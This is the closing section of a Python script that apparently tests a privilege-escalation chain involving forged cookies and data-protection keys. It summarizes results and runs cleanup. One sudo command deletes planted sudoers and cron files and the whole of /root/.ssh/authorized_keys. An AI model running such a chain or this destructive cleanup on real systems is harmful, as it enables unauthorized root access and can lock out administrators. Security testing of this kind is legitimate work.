            "cookieName": meta1.get("cookieName"), "appName": meta1.get("appName"), "dpKeys": meta1.get("dpKeys"),
            "counts": dict(counts), "win_system_diag": win_diag, "last": {k: v for k, v in last.items() if k not in ("forged_cookie", "forged_alice")},
            "sample": {"meta_before": meta1, "meta_after": meta2, "note": "R3 synthetic chain; aggregate booleans in counts"},
        }
        json.dump(summary, open(a.out, "w"), indent=1)
        print(json.dumps({k: summary[k] for k in ("label", "expect", "framework", "os", "uid", "iterations", "generatedTypeCount", "pid_before", "pid_after")}, indent=1))
        print("counts:", json.dumps(dict(counts), indent=1))
    finally:
        if app_proc is not None:
            if a.sudo_app:
                try:
                    p = json.loads(Client(base).req("GET", "/meta")[1]).get("processId")
                    sudo(["kill", "-9", str(p)])
                except Exception:
                    pass
            try: app_proc.kill()
            except Exception: pass
        for c in children:
            try: c.terminate()
            except Exception: pass
        for c in children:
            try: c.wait(timeout=5)
            except Exception:
                try: c.kill()
                except Exception: pass
        if a.root_consumers and os.name != "nt":
            sudo(["sh", "-c", "rm -f /etc/sudoers.d/eop-r3-* /etc/cron.d/eop-r3-cron /tmp/eop-r3-cron-proof /root/.ssh/authorized_keys /tmp/eop-r3-sshd.pid"])

if __name__ == "__main__":
    main()
